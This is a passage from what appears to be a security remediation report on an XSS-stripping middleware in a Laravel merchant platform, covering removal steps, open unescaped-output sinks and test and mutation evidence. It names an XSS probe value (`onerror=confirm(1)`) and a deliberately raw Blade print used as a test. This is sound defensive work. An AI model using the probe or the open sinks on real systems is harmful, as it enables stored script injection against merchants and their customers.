The honest summary of the risk either way: removing the strip restores exactly the lowercase words
`javascript` and `alert` to stored values, at sinks where `onerror=confirm(1)` already works. It
also closes the decode, which is the one place the middleware creates markup that was not there.

---

## 7. The removal recipe, for when the ruling comes

1. In `App\Http\Middleware\XSS::handle()`, delete the `array_walk_recursive` sweep and the
   `$request->merge($input)` that follows it — the decode included, which is what *"let the input
   through intact"* means. **Keep the `super admin` pending-migration gate**: it is a setup check,
   `SecurityTestCase::satisfyUpdaterGate()` exists for it, and removing it reddens unrelated suites.
   `XssStripMutatesMerchantProseTest::test_the_updater_gate_is_still_the_first_thing_the_middleware_does`
   is there so that cannot happen silently.
2. Invert `tests/Feature/Security/XssStripMutatesMerchantProseTest`: the seven corrupted strings
   become round-trips. The file already asserts today that the decode is a no-op on all twelve, so
   the inversion is `assertSame($typed, $stored)` and nothing else.
3. Delete the five `->withoutMiddleware('xss')` exemptions in `routes/web.php` —
   `platform.site_content.update`, `platform.feature_control.{state,target,pilot}` and
   `platform.maintenance.apply` — and the paragraphs of route comment that explain the strip. They
   were GAP-370's option (c), the route-by-route one the register calls the worst of the three.
   `XssStripMutatesMerchantProseTest::test_the_route_by_route_exemptions_are_the_eight_known_ones`
   pins the set in both directions, so this step cannot be half-done. **Note that removing an
   exemption restores the updater gate on those five POST routes**; it can only fire for a
   `super admin` with a pending migration, who could not have reached the screen that posts to them.
4. `CredentialSanitisationTest` and `XssInputSanitizerProposalTest` both measure the live sweep
   through `XSS::STRIPPED_SUBSTRINGS`. The first becomes moot (nothing is rewritten, so nothing
   needs exempting) and the second's §4 ratchet has to be rewritten, which its own docblock already
   says. Neither may be deleted to get green.
5. Decide `App\Support\Security\XssInputSanitizerProposal`'s fate in the same change. It is the
   2026-11-07 repair proposal, nothing calls it, and with the strip gone it is either the
   replacement or it is dead code. J43 as answered says *escaping on output*, so it is dead code —
   but deleting it is a separate, stated act, not a side effect.

---

## 8. What this does not close

| open item | state |
|---|---|
| The strip itself. `GAP-370` stays **OPEN** | the owner's ruling in §6 |
| `R` (19 sites) — a sanitiser on the rich-text writers | `P1-SEC-80 §h` C-5, the owner's |
| `C` (59 sites) — whether merchants may supply CSS/JS/pixel code at all | a product decision, the owner's |
| `M` (63 sites) — the vendored modules' own sinks; each needs a host-side override | the 49 `LandingPage` sites: measured anonymously reachable, writer operator-only (`GAP-391`); the other 14: **one containment statement each, and every one of the 14 is named by an executed case** (five cases cover them: the Campaigns landing render, the EMailBox/Marketing route table, the Helpdesk override pair, the mailable-only census, the ProductAffiliate column-and-writer absence). **FOUR individual CELLS are read and not executed** and the containment document says which — this cell read *"11 of them driven"* until 2026-12-01, which was a count of neither — `docs/security/J43-DISPOSITION-M-CONTAINMENT.md`, `tests/Feature/Security/VendoredModuleRawPrintContainmentTest`. `P1-SEC-75 §f` and `P1-SEC-80 §h` carry the class as leads |
| The **three EMailBox IMAP message bodies** print an external sender's HTML raw in the mailbox owner's own panel | **MEASURED, NOT FIXED and the owner's to settle.** The reader is the merchant who configured those IMAP credentials and nobody else (`EmailboxCredentail::where('created_by', auth()->id())`), so there is no cross-tenant and no anonymous reader; but rendering mail as HTML *is* the feature, and `RichText::clean()`'s allowlist would visibly degrade every merchant's inbox. A webmail decision, not an escaping fix |
| The four fixes are **source-and-value level**: the three views are checked through the real Blade compiler and `variantlist()` by its return value. **No browser ran**, and no rendered storefront page was driven end to end | `RichText`'s own gate (`verify-rich-text-in-chromium.php`) is the pattern if a browser lens is wanted |
| **Ten of the 378 dispositions are `F`, classified from the sink** — a flashed session message. The flashes these print are application sentences and validator messages; a controller that flashed request text or an exception message into one would be a finding this census cannot see from the view. `P1-SEC-75` **INT-2** is the known instance (a module layout printing a flash inside a single-quoted JS string) and is recorded there as latent | a lead, unchanged by this |
| A yajra DataTable's `rawColumns()` and markup built in PHP are deliberately outside this census | `DataTableRawColumnsTest`, `MenuBuilderEscapesStoredValuesTest`, `ReportChartsEscapeSeriesNamesTest` |
| Nothing is deployed, and no migration is involved | the owner's |

---

## 9. Evidence, from the runs

| | |
|---|---|
| `tests/Unit/Security/UnescapedOutputCensusTest` | **14 tests, 4,034 assertions** |
| `tests/Feature/Security/XssStripMutatesMerchantProseTest` | **17 tests, 48 assertions** |
| `tests/Feature/Security/StorefrontFreeTextEscapingTest` | **7 tests, 19 assertions** — 5 of them failing before the fixes |
| `--testsuite=Unit` | **7,501 passed, 1 skipped** — the branch adds the census's 14 to a 7,487 baseline |
| `--testsuite=Contract` | **70 passed** |
| `tests/Feature/Security` | **7,303 passed, 1 skipped** |
| `tests/Feature/Merchant` | **1,235 passed** |
| `tests/Unit/Governance` | **47 passed** |

The two Feature figures were measured with the final test COUNTS in place; a later polish pass
changed assertion counts in the two new files (the sink test compiles the raw view rather than the
comment-stripped source, which is what Blade actually compiles) and added no test, so the counts
above stand and the assertion totals for those two files are the ones in the first three rows.

**Revert-and-redden.** Each of the four fixes reverted alone reddens only its own case (`variantlist`
reddens two, because the second case asserts that an ordinary `Size & Fit` still renders).

**Mutation.** The census: five mutants, four killed — drop a view tree (2 red), drop the `<?=`
spelling (3 red), whitelist any bare variable as safe (2 red), bypass the comment stripper (2 red).
The survivor is **equivalent on this tree**: widening the translation rule to accept a variable key
changes nothing, because no site has that shape. The strings pin: four mutants, four killed — remove
the strip (9 red), make it case-insensitive (6 red), drop `xss` from a panel route group (1 red), add
a sixth `withoutMiddleware('xss')` (1 red). The fixes: three mutants, three killed — escape the
attribute name but not the variant value, `strip_tags` instead of `e()`, and the FAQ answer back to
`{!! !!}`.

**Teeth.** A throwaway view printing `{!! $product->name !!}` was reported by name; the same print
inside a `{{-- --}}` comment was not, and the escaped `{{ }}` form was not. Both runs are the reason
the census reads its source through `Tests\Support\StripsSourceComments`.

**And the comments added beside the four fixes cannot satisfy anything.** Each fix carries a Blade
comment explaining what it replaced, which is how a census gets fooled (CLAUDE.md §3, eight
instances). Two checks: the three edited views were compiled through the application's own Blade
compiler and the output `php -l`'d, all three clean, because `storeUncompiledBlocks()` runs before
`compileComments()` and a directive name inside a comment has produced three HTTP 500s in this
repository; and the FAQ echo was put back to `{!! !!}` **with its explanatory comment left in
place** — the test still failed, because `compileComments()` runs before `compileEchos()` and the
test reads compiler output rather than source text.
